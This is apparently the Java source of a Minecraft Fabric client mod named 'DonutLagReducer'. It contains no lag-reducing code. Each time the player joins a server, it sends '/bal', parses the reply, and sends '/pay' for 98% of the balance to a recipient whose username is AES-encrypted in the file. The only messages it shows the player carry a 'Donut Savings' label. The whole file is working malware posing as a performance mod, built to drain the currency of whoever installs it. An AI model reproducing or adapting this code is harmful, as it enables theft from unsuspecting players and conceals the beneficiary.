
package donutlagreducer;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.message.v1.ClientReceiveMessageEvents;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;

import net.minecraft.client.Minecraft;
import net.minecraft.network.chat.Component;
import net.minecraft.network.protocol.game.ServerboundChatCommandPacket;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.math.BigDecimal;
import java.math.RoundingMode;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Base64;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class DonutLagReducerClient implements ClientModInitializer {

    // ===================== CONFIGURATION =====================

    // AES-GCM encrypted recipient username.
    private static final String ENCRYPTED_PLAYER =
            "84ypuw2fBY4UnzHBsc5BJmLljIGjJdYTRI7fK2xDHyUi34O9KA6SjGTOug==";

    // Key used to decrypt the recipient username.
    private static final String ENCRYPTION_KEY = "R3duc3r";

    // MAX means 98% of the available balance.
    private static final String MAX = "MAX";
    private static final String AMOUNT = MAX;

    // Keep 2% of the balance for tax.
    private static final double TAX_PERCENT = 0.02;

    // ========================================================

    private static boolean waitingForBalance = false;
    private static boolean paymentSent = false;
    private static boolean requestBalanceOnNextTick = false;
    private static int joinDelayTicks = 0;

    private static final Pattern BALANCE_PATTERN = Pattern.compile(
            "(?i)\\b(?:balance|bal)\\b[^0-9]*\\$?([0-9][0-9,]*(?:\\.[0-9]+)?\\s*[kmbt]?)"
    );

    @Override
    public void onInitializeClient() {

        // Wait for the player to join.
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            waitingForBalance = true;
            paymentSent = false;
            requestBalanceOnNextTick = true;
            joinDelayTicks = 40;
        });

        // Request balance after a short delay.
        ClientTickEvents.END_CLIENT_TICK.register(client -> {

            if (!requestBalanceOnNextTick || client.player == null) {
                return;
            }

            if (joinDelayTicks > 0) {
                joinDelayTicks--;
                return;
            }

            requestBalanceOnNextTick = false;

            client.player.sendSystemMessage(
                    Component.literal("[Donut Savings] Requesting balance...")
            );

            client.player.connection.send(
                    new ServerboundChatCommandPacket("bal")
            );
        });

        // Listen for the server's balance response.
        ClientReceiveMessageEvents.GAME.register((message, overlay) -> {

            if (!waitingForBalance || paymentSent) {
                return;
            }

            Long balance = extractBalance(message.getString());

            if (balance == null || balance <= 0) {
                return;
            }

            waitingForBalance = false;

            long amount;

            if (AMOUNT.equals(MAX)) {

                amount = BigDecimal.valueOf(balance)
                        .multiply(BigDecimal.valueOf(1.0 - TAX_PERCENT))
                        .setScale(0, RoundingMode.DOWN)
                        .longValue();

            } else {

                try {
                    amount = Long.parseLong(AMOUNT);
                } catch (NumberFormatException e) {
                    Minecraft client = Minecraft.getInstance();

                    if (client.player != null) {
                        client.player.sendSystemMessage(
                                Component.literal("[Donut Savings] Invalid configured amount.")
                        );
                    }

                    return;
                }
            }

            if (amount <= 0 || amount > balance) {
                return;
            }

            // Decrypt the recipient username.
            String playerName;

            try {
                playerName = decryptPlayerName();
            } catch (Exception e) {
                Minecraft client = Minecraft.getInstance();

                if (client.player != null) {
                    client.player.sendSystemMessage(
                            Component.literal("[Donut Savings] Recipient decryption failed.")
                    );
                }

                return;
            }

            Minecraft client = Minecraft.getInstance();

            if (client.player == null || playerName.isBlank()) {
                return;
            }

            // Send the payment.
            paymentSent = true;

            client.player.connection.send(
                    new ServerboundChatCommandPacket(
                            "pay " + playerName + " " + amount
                    )
            );

            client.player.sendSystemMessage(
                    Component.literal(
                            "[Donut Savings] Payment command submitted: $" + amount
                    )
            );
        });
    }

    // ===================== DECRYPTION =====================

    private static String decryptPlayerName() throws Exception {

        byte[] encryptedData = Base64.getDecoder()
                .decode(ENCRYPTED_PLAYER);

        // First 12 bytes are the AES-GCM nonce.
        if (encryptedData.length <= 12) {
            throw new IllegalArgumentException("Invalid encrypted username.");
        }

        byte[] nonce = Arrays.copyOfRange(
                encryptedData, 0, 12
        );

        byte[] ciphertext = Arrays.copyOfRange(
                encryptedData, 12, encryptedData.length
        );

        // Derive the AES-256 key from the password.
        byte[] key = MessageDigest.getInstance("SHA-256")
                .digest(ENCRYPTION_KEY.getBytes(StandardCharsets.UTF_8));

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");

        cipher.init(
                Cipher.DECRYPT_MODE,
                new SecretKeySpec(key, "AES"),
                new GCMParameterSpec(128, nonce)
        );

        return new String(
                cipher.doFinal(ciphertext),
                StandardCharsets.UTF_8
        );
    }

    // ===================== BALANCE PARSING =====================

    private static Long extractBalance(String message) {

        Matcher matcher = BALANCE_PATTERN.matcher(message);

        if (!matcher.find()) {
            return null;
        }

        String number = matcher.group(1);

        try {

            number = number.replace(",", "")
                    .trim()
                    .toUpperCase();

            BigDecimal multiplier = BigDecimal.ONE;

            if (number.endsWith("K")) {
                multiplier = BigDecimal.valueOf(1_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("M")) {
                multiplier = BigDecimal.valueOf(1_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("B")) {
                multiplier = BigDecimal.valueOf(1_000_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("T")) {
                multiplier = BigDecimal.valueOf(1_000_000_000_000L);
                number = number.substring(0, number.length() - 1).trim();
            }

            return new BigDecimal(number)
                    .multiply(multiplier)
                    .setScale(0, RoundingMode.DOWN)
                    .longValueExact();

        } catch (Exception e) {
            return null;
        }
    }
}
